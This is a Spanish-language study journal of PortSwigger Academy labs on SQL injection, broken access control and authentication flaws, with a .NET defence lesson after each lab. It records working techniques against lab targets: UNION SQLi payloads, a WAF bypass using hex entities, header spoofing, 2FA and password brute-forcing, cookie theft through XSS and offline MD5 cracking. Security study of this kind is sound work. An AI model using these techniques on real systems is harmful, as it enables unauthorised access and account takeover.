2. **La defensa de raíz es la consulta parametrizada.** El time-based (Lab 2) prueba que tapar canales de salida no basta: aunque cierres UNION, errores y diferencias de contenido, el reloj siempre queda. Una vez que la inyección existe, ningún "ocultar la salida" te salva. Nunca concatenar input en el SQL.

### Pendiente
- Terminar lo que queda de SQLi: **OAST / out-of-band** (⚠️ usa Burp Collaborator, que es solo de la Pro → con Community hace falta alternativa tipo interactsh), *SQLi in different contexts*, *second-order*, *How to prevent SQL injection*.
- Retos del script: **búsqueda binaria** (O(log n) en vez de O(n)) y **paralelismo** con `ThreadPoolExecutor`.
- **Redo en frío** del lab de Oracle (conditional errors) — miércoles/jueves.

### 2026-10-18 (domingo) —  PortSwigger · SQLi con bypass de WAF vía codificación XML

**Lab:** *SQL injection with filter bypass via XML encoding* → **SOLVED**
**Credenciales:** `administrator` / `ttnk6t1b1cdakj80gd9o`
**Honestidad:** revisé la solución tras atascarme, pero para **descubrir una herramienta** (`<@hex_entities>` de Hackvertor) que no se puede deducir, no para que me dieran la respuesta. El SQL, el UNION y la concatenación los razoné yo.

### El concepto: explotar el desacuerdo entre capas
La inyección va en un cuerpo XML (stock check) y hay un WAF que bloquea palabras clave SQL. El bypass:
1. Codifico las keywords como **entidades hex HTML** (`&#x53;` = 'S'…).
2. El **WAF** inspecciona el cable, ve solo entidades → no reconoce `SELECT`/`UNION` → pasa.
3. El **parser XML** decodifica las entidades de vuelta a SQL *después* del WAF.
4. La **BBDD** ejecuta el SQL ya limpio.
→ WAF y BBDD leen cosas distintas del mismo mensaje. Esa es la idea de "SQLi en distintos contextos".

### SQL
`1 UNION SELECT username || '~' || password FROM users`
- El stock se muestra como **un solo valor** → concateno usuario y contraseña con `||` y un separador `~` para sacar ambos por esa única columna.

### Herramienta: Hackvertor
- `<@hex_entities>SQL plano<@/hex_entities>` codifica el contenido al enviar.
- **Cierre `<@/hex_entities>`** (la barra va DESPUÉS del `@`) — mi fallo inicial era `</@...>`.
- Dentro va texto plano; Hackvertor codifica todo. No pre-codificar a mano.
- Descubierto de paso: el flujo de **Repeater** (enviar, modificar, reenviar).

### Reflexión AppSec (a mi trabajo .NET)
Un WAF que filtra por lista de palabras clave **es esquivable** cambiando de codificación o de contexto. No es una defensa de verdad, es un parche. La defensa real sigue siendo: **consulta parametrizada** en la capa de datos, y **normalizar/canonicalizar** la entrada ANTES de validarla (si validas antes de decodificar, validas algo que no es lo que ejecutará la BBDD).

### Pendiente
- 2 labs de OAST (requieren trial de Pro — sesión dedicada).
- Second-order SQLi y "How to prevent SQL injection" (cierre del módulo).
- Redo en frío del Oracle (conditional errors) — mié/jue.

<a id="mod-access-control"></a>

### 2026-10-19 (lunes) — PortSwigger · Access Control (4 labs) — arranque del módulo

**Tema:** Access control / Broken Access Control (OWASP A01). 4 labs resueltos, el último sin mirar solución.
**Hilo conductor del día:** todos son el servidor **confiando en algo que controla el cliente**. El control de acceso se decide en el servidor, sobre datos de confianza, no sobre lo que manda el navegador.

### Lab 1 — Unprotected admin functionality
Panel de admin sin protección, en `/administrator-panel`. Lo descubrí en **`/robots.txt`**.
- Lección: **oscuridad ≠ control de acceso.** Y `robots.txt` delata justo las rutas que quieres "ocultar".

### Lab 2 — Unprotected admin (URL impredecible)
La URL (`/admin-kqpdte`) estaba expuesta en el **JavaScript del cliente** (un `if (admin)` que renderiza el enlace).
- Lección: **todo lo que llega al navegador es público.** La lógica del cliente es UX, no seguridad. Renderizar solo-para-admin no oculta el endpoint.

### Lab 3 — Admin identificado por cookie forjable
Logueado como `wiener:peter`, con el inspector cambié la cookie `Admin` de `false` a `true` → panel habilitado → borré a carlos.
- Lección: el servidor **confiaba en una cookie editable** para decidir el rol. Decisión de autorización sobre dato controlado por el cliente = roto.
- Defensa: el rol se determina en servidor desde la identidad autenticada (sesión firmada/cifrada), nunca desde una cookie que el usuario puede tocar.

### Lab 4 — Rol modificable en el perfil (mass assignment) — *sin solución*
El panel pedía `roleid` 2. En el endpoint de cambiar email, mandé la petición a Repeater y añadí un campo que no estaba:
`{"email":"wiener@normal-user.net", "roleid": 2}`
→ respuesta con `"roleid": 2` → panel de admin → borré a carlos.
- Lección: **mass assignment / over-posting.** El endpoint vincula TODO el cuerpo al objeto usuario, incluido `roleid`, que el usuario no debería poder tocar. Escalada de privilegios metiendo un campo de más.

### Reflexión AppSec (a mi trabajo .NET) — la del día
- **Autorización SIEMPRE en el servidor, por rol, sobre la identidad autenticada** (`[Authorize(Roles="Admin")]` en el endpoint), nunca sobre cookies, JS ni URLs "raras".
- **Mass assignment:** usar **DTOs** que expongan solo los campos editables (email), NUNCA enlazar la entidad directamente desde el body. Es exactamente el "DTOs frente a mass assignment" de mi proyecto — hoy lo he visto explotado en vivo.
- Nunca poner rutas sensibles en `robots.txt`.

### 2026-10-21 (miércoles) — PortSwigger · Access Control: bypass por X-Original-URL
*(arrastrado del 2026-10-20: 1h30 el martes + cierre hoy)*

**Lab:** URL-based access control circumvented (front-end bloquea `/admin`) → **SOLVED**, sin solución.
**Técnica:** el back-end soporta la cabecera `X-Original-URL`. Pido una ruta permitida y sobrescribo la ruta real:
`GET /?username=carlos` + `X-Original-Url: /admin/delete` → borra a carlos.
- El `username` va en la **query de la petición real** (X-Original-URL solo cambia la ruta, no los parámetros). De ahí el "missing parameter username" hasta que lo moví.
- Erratas que me costaron: faltaba la `/` y se duplicó `HTTP/2` en la línea de petición. Lección: leer el request entero, carácter a carácter.

**Concepto:** control de acceso en la capa equivocada = **desincronización front-end/back-end**. El proxy filtra por ruta; el back-end reconstruye la URL desde una cabecera que controla el atacante. Dos capas que leen cosas distintas del mismo mensaje (mismo patrón que el bypass XML con Hackvertor).

**Defensa (.NET):** autorizar SIEMPRE en el back-end, por endpoint y por rol; no delegar el control en el proxy/front-end; no confiar en cabeceras cliente (`X-Original-URL`/`X-Rewrite-URL`) para enrutar o autorizar.

### 2026-10-22 (jueves) — PortSwigger · Access Control (3 labs)

**Resumen:** 1 bypass de control por método HTTP + 2 sabores de IDOR (horizontal).
**Patrón del día:** *oscuridad ≠ control de acceso*, en todas sus formas — y el control tiene que vivir en el **back-end**, no en el borde ni en "ids difíciles".

### 1 · Method-based access control can be circumvented  *(2 días: ~1h45 el miércoles + cierre hoy)*
- **Técnica:** el front-end restringe `POST /admin-roles` a admins, pero no otros métodos. Con cookie de wiener: `POST`→"Unauthorized"; `POSTX`→"missing parameter" (diagnóstico: ya pasé el front-end, el back-end no lee el body); convertir a `GET` (Burp → "Change request method") mueve los params a la query → `GET /admin-roles?username=wiener&action=upgrade` → wiener a admin.
- **Lecciones:** la sesión también es una variable a manipular (cambiar la cookie al usuario de bajo privilegio). Dónde viven los params depende del método (POST→body, GET→query). Honestidad: revisé solución + vídeo tras 1h45.
- **Defensa (.NET):** autorizar en el back-end por rol, **independiente del método HTTP**; tratar métodos no estándar como no permitidos.

### 2 · IDOR — escalada HORIZONTAL (id entero)
- **Técnica:** en `GET /my-account?id=wiener` cambié `id` a `carlos` → cuenta de carlos con su API key, sin comprobar propiedad.
- **Concepto:** referencia directa a objeto controlada por el cliente sin autorización a nivel de objeto. **OWASP API #1 — BOLA.**
- **Defensa (.NET):** verificar dueño antes de devolver (`if (recurso.OwnerId != usuarioActual.Id) Forbid()`).

### 3 · IDOR con GUIDs (horizontal)
- **Técnica:** el `id` es un GUID no adivinable. Encontré el GUID de carlos **filtrado en un comentario**, lo puse en mi `my-account` → API key.
- **Lección:** un identificador impredecible NO es control de acceso — es oscuridad: el GUID se filtra donde se referencia al usuario, y aunque no se filtrara, el servidor sigue sin comprobar propiedad. GUID = defensa en profundidad, no la defensa.
- **Defensa (.NET):** autorización a nivel de objeto; no exponer GUIDs ajenos sin necesidad.

### 2026-10-23 (viernes) — PortSwigger · Access Control: IDOR (2 labs)  *(cerrado ~00:45)*

**Tema:** IDOR / id controlado por parámetro, dos variantes de fuga de datos.

### 1 · User ID controlled by request parameter — data leakage in redirect
- **Técnica:** cambié `wiener`→`carlos` en la petición. La app redirige (no autorizado a ver la página), pero el **cuerpo de la respuesta** ya contiene la API key antes del redirect (visible en Burp).
- **Lección:** un redirect NO protege nada. El servidor generó y envió el dato y luego redirigió. El control debe impedir que el dato se genere/devuelva, no mover el navegador después.

### 2 · User ID controlled by request parameter — password disclosure
- **Técnica:** cambié `id` a `administrator`. La contraseña venía pre-rellenada en un campo `type=password` → en claro en el HTML. La leí del código fuente → login como admin → borré a carlos.
- **Clave obtenida:** `ufgplttmyllpqp33v6i0`
- **Me costó / aprendí:** llegaba a ver la password pero no validaba el lab → era un **espacio en blanco** pegado al copiar. Ojo al copiar tokens.
- **Lección:** el enmascarado (`type=password`) es solo visual; el valor va en claro. Una contraseña nunca debe enviarse al cliente.

### Defensa (.NET) — común a los dos
- Autorizar **antes de generar/devolver** el dato (no redirigir después de haberlo mandado).
- **Nunca** enviar contraseñas al cliente; no pre-rellenar campos de password. Almacenar con hash; no devolver.
- Autorización a nivel de objeto sobre el `id` de la petición (BOLA / OWASP API #1).

### 2026-10-24 (sábado) — PortSwigger · Access Control: cierre del módulo (2 labs)

**Access Control COMPLETO** — primer módulo del núcleo AppSec.

### 1 · Multi-step process with no access control on one step
- **Técnica:** el cambio de rol tiene varios pasos; el de confirmación NO re-verifica autorización. Envié ese paso con cookie de wiener → me promocioné.
- **Honestidad:** miré la solución tras 30 min (orden de las cookies).
- **Lección:** cada paso de un flujo multi-paso debe comprobar autorización; no asumir que el paso intermedio es seguro por venir del primero.

### 2 · Referer-based access control
- **Técnica:** el acceso a `/admin-roles` se controla por la cabecera `Referer`. Replay con cookie de wiener + `Referer: .../admin` + `username=wiener` → admin.
- **Lección:** el `Referer` lo pone el cliente → falsificable. Controlar acceso por una cabecera cliente es roto. Misma raíz que X-Original-URL y method-based.

### Defensa (.NET) — resumen del módulo
Autorización en el **back-end**, por rol y a nivel de objeto, **en cada acción y cada paso**, independiente de método, cabeceras (`Referer`, `X-Original-URL`), cookies e ids. Nada de oscuridad ni de confiar en el front-end.

### (extra) SQLi — completar pendientes + redo en frío
Completados los labs de SQLi que la plataforma no tenía marcados (WHERE/hidden data, versión Oracle, listing Oracle, time delays). Mismas técnicas ya dominadas; sin novedad, solo cierre.
- **Redo en frío — Blind SQLi conditional errors (Oracle): resuelto solo.** Confirma que la técnica está aprendida (era el pendiente). Oráculo = status 500 (error) vs 200.
- **Reincidencia a fichar:** las **comillas tipográficas** (`’ ‘`) volvieron a romper el payload → siempre comillas rectas `'`. (2ª vez.)
- **Estado SQLi:** módulo completo **salvo los 2 de OAST** (necesitan Burp Collaborator / Pro → semana de trial).

<a id="mod-auth"></a>
<a id="auth-password-login"></a>

### 2026-10-26 (lunes) — Authentication

### Lab: Username enumeration via different responses ✅
- **Tooling gotcha (Mac/RTF):** el wordlist llegó sucio a Burp — cabecera `\outl0\strokewidth0...`
  y una `\` al final de cada línea. Causa: pasó por rich text (TextEdit/copia con estilo) en vez de
  texto plano. Lección reforzada: *vacío ≠ negativo* — 0 aciertos habría sido lista podrida, no
  ausencia de usuarios. Arreglo: lista en texto plano + Clear y re-pegar.
- **Concepto:** enumeración en 2 fases, NO fuerza bruta combinada. (1) password fija, variar user,
  buscar la respuesta *diferente*; (2) con el user válido, variar password → 302. ~200 peticiones,
  no 10.100 (el Cluster bomb estaba sobredimensionado; aquí va **Sniper**, una lista por posición).
- **Ruido a vigilar:** un timeout de Burp Community desincroniza el oráculo — una respuesta puede
  desmarcarse por *lenta*, no por *distinta*. Reláncala antes de creerla (igual que el time-based SQLi).
- **Credenciales:** user `au` / pass `112233`.
- **Defensa en .NET:** error genérico idéntico (mismo texto + status) para user-inexistente y
  password-incorrecta; tiempo de respuesta constante para evitar timing oracle; rate limiting + lockout.
- **Resultado:** resuelto. Primera técnica de enumeración de usuarios en el banco.

### 2026-10-27 (martes) — Authentication

### Lab: Username enumeration via response timing ⏳ → (resuelto el 28)
- Toda la sesión atascado sin solventarlo. Me topé primero con la defensa: "too many incorrect login
  attempts... 30 minute(s)" = rate limiting / lockout por IP. (Olvidé registrar la bitácora este día.)

### 2026-10-28 (miércoles) — Authentication

### Lab: Username enumeration via response timing ✅
- **Dos obstáculos encadenados, resueltos juntos en una sola request:**
  1. **Lockout por IP** → bypass con cabecera `X-Forwarded-For` (un valor distinto por intento). El server
     confía en una cabecera que controla el cliente = mismo patrón que Access Control (`Admin=true` en cookie).
     *Investigación legítima:* el nombre de la cabecera y su uso en Burp no se deducen; el razonamiento (variar
     lo que me identifica) sí era mío.
  2. **Oráculo = tiempo** → password muy larga (100+ chars) para amplificar el delta. El server solo hashea
     si el user existe → user válido tarda más. Reloj como oráculo (= time-based blind SQLi).
- **Credenciales:** `aix` / `thunder`.
- **Defensa en .NET:** (1) no confiar en `X-Forwarded-For` para rate limiting salvo detrás de proxy propio
  y con allowlist; contar por cuenta además de por IP. (2) tiempo constante: verificar siempre contra un
  hash dummy aunque el user no exista (evita el short-circuit que crea el timing oracle). (3) mensaje de
  error genérico idéntico.
- **Meta:** protocolo de atasco bien aplicado — investigar la herramienta (XFF) ≠ que te den la respuesta.

### 2026-10-29 (jueves) — Authentication

### Lab: Broken brute-force protection, IP block ✅
- **El bug es de lógica, no de fuerza:** la protección bloquea tras 3 fallos, pero **el contador se
  resetea con cada login exitoso**. Patrón explotado: fallo, fallo, [login válido con el user de ejemplo],
  fallo, fallo, [login válido]... nunca se llega al techo de 3, y se recorre el diccionario de `carlos`
  a razón de 2 intentos por ciclo.
- **Diagnóstico diferencial (los descartes que ayudaron):**
  - `X-Forwarded-For` / `X-Real-IP` → **sin efecto**. Lección: este lockout NO cuenta por IP sino por
    **cuenta de usuario**. (Ayer XFF funcionó porque aquel iba por IP; hoy no. El fallo me dijo dónde
    NO estaba la lógica.)
  - Rate limit de concurrencia a 1 → tampoco. Confirmó que el problema no era de velocidad.
- **Credenciales:** `carlos` / `qazwsx`.
- **Defensa en .NET:** el contador de intentos fallidos **no debe resetearse con un login exitoso de
  OTRA cuenta/sesión**; contar fallos por cuenta objetivo de forma persistente (y por IP a la vez).
  Un lockout con cooldown temporal (no reseteable por un acierto intercalado) cierra este hueco.
  Considerar bloqueo progresivo + alerta tras N fallos.
- **Meta:** resuelto con patrón propio tras 45 min; la solución oficial me pareció menos efectiva que la
  mía → criterio propio emergiendo. Protocolo de atasco bien aplicado.

### 2026-10-30 (viernes) — Authentication

### Lab: Username enumeration via account lock ⏳ (en curso)
- 1h 45min sobre el lab sin dar con el montaje correcto. Atascado en cómo acumular intentos sobre la
  misma cuenta para disparar el lockout. Cerrado sin resolver; retomado el 31.
- (Nota: día sin cierre, pero sesión real. Cuenta.)

### 2026-10-31 (sábado) — Authentication

### Lab: Username enumeration via account lock ✅
- **Oráculo = account lockout.** Un usuario que EXISTE se bloquea tras N fallos y cambia su respuesta
  ("too many incorrect login attempts"); uno inexistente nunca se bloquea → no hay cuenta que bloquear.
  Ese cambio de respuesta delata al usuario válido.
- **Montaje correcto (lo que me costó):** ataque **Sniper** sobre una posición en `username`, password
  fijo e inválido. Lista = cada usuario candidato repetido en bloque seguido (necesario para acumular
  intentos sobre la MISMA cuenta). Ordenar resultados por **Length** → el bloque que se desmarca es el user.
- **Errores de los que aprendí:**
  - Primer intento con lista de solo 2 usuarios (carlos, root) → variedad a cero. Repeticiones ≠ variedad:
    las repeticiones disparan el bloqueo, la variedad de usuarios encuentra cuál tiene cuenta.
  - **El umbral era 4, no 3.** Asumí el número; el servidor mandaba. Lección madre: ante un contador,
    pon margen holgado (8 rep.) y deja que el comportamiento revele el umbral. Con 3 no habría saltado.
  - XFF/X-Real-IP no aplicaban: aquí el lockout es por CUENTA, no por IP.
- **Credenciales:** `af` / `123qwe`.
- **Defensa en .NET:** account lockout está bien como defensa, pero NO debe filtrar enumeración →
  mismo mensaje genérico aunque la cuenta esté bloqueada (no revelar "cuenta bloqueada" vs "credenciales
  inválidas"); tiempo de respuesta constante; combinar con lockout por IP y CAPTCHA progresivo.
- **Meta:** ~2 días (vie 1h45 + sáb). El oráculo vive en el cambio de respuesta según estado interno
  del servidor (existe / bloqueada), igual que en los blind SQLi.

### Lab: Broken brute-force protection, multiple credentials per request ✅ (EXPERT)
- **El fallo de diseño real:** el endpoint acepta el campo `password` como **array JSON**, y el server
  itera todas las claves de la lista dentro de UNA sola petición. El contador de bloqueo cuenta *requests*,
  no *credenciales dentro del request* → un diccionario entero viaja en 1 petición y nunca cruza el umbral.
  Payload: `{ "username": "carlos", "password": ["123456", "...", "pepper", ...] }`.
- **Resuelto por DOS vías (ambas al mismo resultado):**
  1. **Array JSON** con todas las claves candidatas en el campo `password` → el server las prueba todas
     en una request. (La que explota el bug de diseño.)
  2. **Reinicio del contador:** intercalando un usuario/clave aleatorios cada 3 intentos para no tocar
     el umbral de bloqueo y recorrer el diccionario. (Rodeo artesanal.)
  - Las dos convergieron en la misma credencial → confirmación cruzada del hallazgo (misma disciplina
    de reconfirmar positivos que en el time-based SQLi).
- **Credenciales:** `carlos` / `pepper`.
- **Defensa en .NET:** model binding estricto — `password` debe ser `string`, nunca una colección;
  rechazar/normalizar un escalar que llega como array. Validar el esquema del body (un solo par
  usuario/contraseña por petición). Contar intentos por credencial probada, no por request.
- **Meta:** modo **expert** resuelto por las dos vías; confirmación cruzada del resultado.

### 🏁 Bloque cerrado: Vulnerabilities in password-based login
- 7 labs completados: enumeración (different / subtly different / timing) + brute-force protection
  (IP block / broken IP block / account lock / multiple credentials per request).
- Hilo conductor de todo el bloque: **el servidor responde distinto según su estado interno**, y las
  defensas (lockout, rate limit) fallan cuando su LÓGICA es rompible, no su fuerza.

<a id="auth-mfa"></a>

### 2026-11-01 (domingo) — Authentication · 2FA

### Lab: 2FA simple bypass ✅ (Apprentice)
- **El bug:** el 2FA no se fuerza en el back-end. Tras introducir usuario/contraseña vas a la pantalla
  del código, pero si navegas directo a una página post-login (/my-account) SIN enviar el código, el
  server deja entrar igual. La segunda verificación no bloquea el acceso.
- **Defensa en .NET:** el estado "2FA pendiente" debe bloquear TODO recurso autenticado hasta
  completarse; no basta con mostrar la pantalla del código — el back-end rechaza cualquier recurso
  protegido mientras el 2º factor no se valide.

### Lab: 2FA broken logic ✅ (Practitioner)
- **Dos capas en este lab:**
  1. **Fallo de lógica:** el código 2FA y la identidad verificada viven en parámetros separados
     (`verify` en cookie + `mfa-code`) que el back-end NO cruza. Forjando `verify=carlos` se ataca la
     cuenta de Carlos sin ser él. Patrón: desincronización entre dos datos que el servidor lee por
     separado (= familia Access Control, "el server confía en algo que controla el cliente").
  2. **Fuerza bruta del código:** al no tener acceso al email de Carlos, el código de 4 dígitos
     (0000–9999) hay que sacarlo por fuerza bruta sobre `verify=carlos`.
- **Mecánica clave aprendida (lo que me costó anoche):** forzar `verify=carlos` desde el PRIMER login
  rompe el estado de la propia sesión → logout. Hay que hacer login honesto de wiener primero y cambiar
  `verify` solo en el paso del código. Repeater no encadena el Set-Cookie automáticamente: hay que
  sincronizar sesión + código del mismo flujo a mano.
- **Herramienta — el salto de nivel:** Burp Community estrangula Intruder → fuerza bruta inviable ahí.
  **Resuelto con script propio de Python 3** recorriendo 0000–9999 contra /login2 con verify=carlos.
  De usar herramientas a construirlas, otra vez (igual que en SQLi).
- **Código obtenido:** `1242`.
- **Defensa en .NET:** (a) el mfa-code DEBE estar vinculado a la cuenta de la sesión — nunca aceptar un
  código verificado contra una identidad distinta de la autenticada en el 1er factor. (b) Rate limiting /
  lockout sobre el endpoint del código: 4 dígitos sin límite de intentos = 10.000 combinaciones triviales.
  (c) Caducidad corta del código y un solo uso.
- **Meta:** concepto resuelto anoche (sáb/dom madrugada), ejecución + brute-force cerrada hoy. El redo en
  frío de este conviene (la coreografía de peticiones fue lo costoso, no el concepto).

### 2026-11-03 (martes) — Authentication · 2FA

### Lab: 2FA bypass using a brute-force attack ✅ (cierra lo de ayer)
- **Resuelto con script propio de Python 3** (Burp Community estrangula Intruder → fuerza bruta inviable
  ahí). Código encontrado: `0832`, confirmado con oráculo estricto (`status=302, loc=/my-account?id=carlos`).
- **La causa raíz del "código incorrecto" de ayer era el ritmo, no la lógica:** `sleep(0.04)` saturaba
  el lab → ráfagas de HTTP 500. La rama de error contaba el 500 como "código incorrecto" y avanzaba,
  saltándose el código bueno. Fix doble: (a) `sleep` 0.04 → 0.25 (deja de petar el server); (b) tratar
  **500 = reintentar el mismo número**, nunca como incorrecto. Con eso, 0832 apareció a la primera pasada.
- **Oráculo estricto = clave.** Éxito SOLO si `302 + /my-account` (no "no aparece el error"). Evitó el
  falso positivo que ayer cantaba "encontrado" al primer intento. *Verde ≠ limpio* aplicado y resuelto.
- **Arquitectura final del script:** una sola `requests.Session()`; `login()` abre la ventana 2FA;
  csrf FIJO leído una vez (fuera del bucle); bucle secuencial (sin hilos); re-login + nuevo csrf al
  detectar deslogueo; 500 reintenta; prints de diagnóstico (status/location/cookies).
- **Meta — lo que de verdad aprendí (2 días):** no fue "resolver un lab", fue **depurar una herramienta
  propia** cazando 4 bugs: sesión-por-intento, hilos contraproducentes, csrf dentro del bucle (→500),
  oráculo por descarte. Y cuándo NO paralelizar. Trabajo de ingeniero.
- **Defensa en .NET:** código 2FA de 4 dígitos SIN rate limiting = 10.000 combinaciones triviales →
  throttling/lockout estricto en el endpoint del código, caducidad corta y un solo uso. El deslogueo
  tras N fallos ayuda pero no basta si se puede re-loguear en bucle sin fricción (CAPTCHA/backoff).

### 🏁 Sub-bloque cerrado: Vulnerabilities in multi-factor authentication (3/3)
- 2FA simple bypass · 2FA broken logic · 2FA bypass via brute-force. MFA completo.
- Siguiente en la secuencia: **Vulnerabilities in other authentication mechanisms** (5 labs).

<a id="auth-other"></a>

### 2026-11-04 (miércoles) — Authentication · Other mechanisms

### Lab: Brute-forcing a stay-logged-in cookie ✅
- **Esquema de la cookie descifrado:** `stay-logged-in = base64( usuario : md5(contraseña) )`.
  Decodificado con Hackvertor; confirmado que md5("peter") = 51dc30dd...c770 (la contraseña de wiener).
- **Concepto clave — los hashes NO se decodifican/revierten:** son de una sola dirección. Se rompen
  probando candidatas HACIA ADELANTE (md5 de cada palabra) hasta que una coincide. Hackvertor no
  "desencripta" MD5; yo confirmé la receta hasheando un valor conocido y comparando.
- **Ataque (Intruder Sniper sobre GET /my-account?id=carlos):**
  - Posición §§ sobre el valor de la cookie `stay-logged-in` (NO sobre el password del login — el bug
    está en la cookie persistente forjable, no en el login).
  - Payload Processing (3 reglas anidadas): Hash MD5 → Add Prefix `carlos:` → Base64-encode.
    Construye base64(carlos:md5(candidata)) por cada palabra del diccionario.
  - Diccionario de ~100 contraseñas comunes.
- **El obstáculo final (lo que me costó 2h):** mientras la petición llevara mi cookie `session` de
  wiener, el server me identificaba por ELLA e ignoraba la stay-logged-in forjada → todas las respuestas
  idénticas (200/3363, o 302 tras logout). **Fix: quitar `; session=...` de la línea Cookie del ataque**,
  dejando SOLO stay-logged-in. Entonces el server se apoya en la cookie atacada.
  → Patrón madre: el server confía en el dato que yo controlo; hay que controlar CUÁL dato le llega.
- **Oráculo:** cookie válida = 200 + longitud distinta (req 70: 200/3450); inválidas = 302/173.
  La contraseña de carlos es el payload de esa fila.
- **Defensa en .NET:** NUNCA construir un token "recordarme" con un esquema predecible/forjable
  (user:md5(pass) es reversible por diccionario y encima filtra que el hash es de la contraseña).
  Usar tokens aleatorios opacos (criptográficamente seguros) almacenados server-side y asociados a la
  sesión; nunca derivables de datos del usuario. Rate limiting también en validación de cookies persistentes.
- **Burp aprendido:** Payload Processing con reglas encadenadas (hash + prefix + encode) = alternativa
  limpia a anidar Hackvertor a mano. Nueva herramienta en el banco.

### 2026-11-05 (jueves) — Authentication · Other mechanisms

### Lab: Offline password cracking ✅ (Practitioner)
- **Tres técnicas encadenadas:** stored XSS → exfiltración de cookie → cracking offline de MD5.
- **1. Punto de inyección (error inicial):** probé meter el exploit en `?id=` de /my-account — NO es
  inyectable, solo selecciona la cuenta. El XSS real es **almacenado, en los comentarios del blog**.
  Lección: identificar la superficie correcta antes de montar nada; confirmar con `<script>alert(1)</script>`.
- **2. Exfiltración:** comentario con XSS que lee `document.cookie` y lo manda al exploit server; la
  cookie de carlos queda en el **Access log**. Identifiqué la línea víctima por el user-agent
  `Mozilla/5.0 (Victim)` (la otra era la mía, wiener).
- **Concepto clave — `document.cookie` solo ve cookies SIN HttpOnly:** por eso robé `stay-logged-in`
  (y `secret`) pero NO la `session` (HttpOnly, invisible a JS). Ahí está la defensa.
- **3. Decodificación (dos capas):** el log lleva URL-encoding (`%3D`=`=`, `%3B`=`;`); dentro, el valor
  de `stay-logged-in` es base64. Me lié cogiendo la cookie `secret` (basura) en vez de `stay-logged-in`.
  Base64-decode del valor correcto → `carlos:26323c16d5f4dabff3bb136f2460a943`.
- **4. Cracking offline con John the Ripper:**
  - Modelo mental corregido: John/hashcat NO son el diccionario; son el **motor**. El diccionario
    (`rockyou.txt`) es un archivo aparte. El motor hashea cada palabra y compara. = Mismo principio que
    el Payload Processing de Burp, pero local y a millones/seg.
  - `john --format=raw-md5 --wordlist=rockyou.txt hash.txt` → `--show` para ver el resultado.
  - **Fallo diagnosticado:** primera pasada 0 cracked porque mi rockyou estaba truncado (59.186 líneas
    vs ~14,3M del completo). Bajé el rockyou entero → crackeado en 2 seg.
  - **Contraseña de carlos: `onceuponatime`** (MD5 `26323c16d5f4dabff3bb136f2460a943`).
- **Concepto madre — "offline":** el hash se crackea en MI máquina, SIN tocar el servidor → sin rate
  limit, sin lockout, sin 2FA que valga. Robado el hash, TODAS las defensas de login que rompí estas
  semanas son inútiles. Por eso robar hashes es catastrófico.
- **Defensa en .NET (por capas):**
  - `HttpOnly` en toda cookie sensible → un XSS no puede robarla con `document.cookie`.
  - NUNCA guardar un hash de contraseña en una cookie.
  - Contraseñas en reposo con **bcrypt/Argon2 + sal**, jamás MD5 sin sal.
  - Raíz de todo: prevenir el XSS (output encoding + CSP). Sin XSS, no hay robo de cookie.
- **Herramientas nuevas al banco:** John the Ripper, CrackStation, exploit server + Access log.

### 2026-11-06 (viernes) — Authentication · Other mechanisms

### Lab: Password reset broken logic ✅ (Apprentice)
- **El bug es de lógica: el token de reset NO se valida.** El formulario de /forgot-password manda un
  `temp-forgot-password-token` (en URL y en body) + `username` + nueva contraseña. El servidor NO
  comprueba que el token exista, sea válido ni que pertenezca al usuario → se puede **vaciar el token**
  y el reset sigue adelante.
- **El ataque:**
  1. Pedir reset de MI cuenta para ver la estructura de la petición (token + username en el body).
  2. Vaciar `temp-forgot-password-token=` (en el `?...=` de la URL y en el body) y cambiar
     `username=carlos`, con `new-password-1/2` a mi elección.
  3. Enviar → la contraseña de carlos queda cambiada a `peter`. Login como carlos → lab resuelto.
- **Patrón madre otra vez:** el servidor confía en datos que controla el cliente — el `username` dice a
  quién resetear, y el token (que debería atar la operación a un usuario) ni se valida → "falla abierto"
  cuando el token va vacío.
- **Gotcha de entorno (1h perdida):** durante ~1h los correos de reset NO llegaban al email client.
  Solución: limpiar caché y cookies del navegador → volvieron. No era el lab ni mi método, era estado
  sucio del navegador. Apuntar como causa a descartar si un flujo de email se cuelga.
- **Defensa en .NET:**
  - El token de reset debe: existir, no haber caducado, ser de **un solo uso** y estar **atado al
    usuario** en el servidor. Token vacío/ausente = rechazo, nunca "pasa".
  - **Derivar el usuario objetivo DEL TOKEN**, no de un `username` que manda el cliente. El cliente no
    debe poder decir a quién se le cambia la contraseña.
  - Token aleatorio criptográficamente seguro, invalidado tras usarse o al cambiar la contraseña.
 
### 2026-11-07 (sábado) — Authentication · Other mechanisms

### Lab: Password reset poisoning via middleware ✅ (Practitioner)
- **El bug:** el enlace del email de reset se construye con el host que viene en la cabecera
  `X-Forwarded-Host`, que el atacante controla. El middleware confía en ella para montar la URL absoluta.
- **Cadena de ataque (cada pieza ya vista esta semana):**
  1. Pedir reset de carlos (`username=carlos`) + cabecera `X-Forwarded-Host: <mi exploit server>`.
  2. El servidor genera el token REAL de carlos pero monta el enlace apuntando a MI dominio.
  3. El bot carlos clica el enlace de su email (user-agent `(Victim)` en el log).
  4. Su token válido cae en el **Access log** del exploit server.
  5. Uso el token en la URL REAL del lab → nueva contraseña → login como carlos.
- **NO es la técnica del lab anterior:** aquí el token SÍ se valida y está atado a su usuario; no se puede
  vaciar ni reusar entre usuarios. El truco es hacer que el token legítimo de carlos ME llegue a mí.
- **Error de mecánica (lo que me costó):** puse `X-Forwarded-Host: https://exploit-....net/exploit`
  (URL completa) en vez del **host a secas**. El servidor construye `https:// + {host} + /ruta?token`,
  así que me quedaba `https://https://.../exploit/forgot-password...` → enlace roto → nada llegaba al log.
  Fix: `X-Forwarded-Host: exploit-xxxx.exploit-server.net` (solo el dominio, sin esquema ni ruta).
  Lección: un Host es un dominio, NO una URL. Verificar el formato de un parámetro antes de asumirlo.
- **Token capturado:** `agqw8i8eslauqrttl7eb0nhtcsqera50`.
- **Familia conocida:** `X-Forwarded-Host` es hermana del `X-Forwarded-For` del lab de 2FA brute-force —
  cabeceras que el atacante controla y el servidor se cree.
- **Defensa en .NET:**
  - NUNCA construir URLs absolutas (y menos en emails) a partir de `Host` / `X-Forwarded-Host`. El dominio
    de los enlaces debe ser **configuración fija del servidor**, no venir en la petición.
  - Validar / allowlist del header Host; ignorar `X-Forwarded-*` salvo detrás de un proxy propio de confianza.
  - Token de reset: de un solo uso, caducidad corta, atado al usuario (eso aquí ya estaba bien).

### Lab: Password brute-force via staying logged in ✅ (Practitioner)
- **El oráculo = "New passwords do not match".** La función de cambio de contraseña pide current-password
  + new-password-1 + new-password-2. Truco: pongo los dos "new" DISTINTOS a propósito y fuerza-bruteo el
  current-password de carlos (Intruder, username=carlos):
  - current incorrecto → "Current password is incorrect" (uniforme).
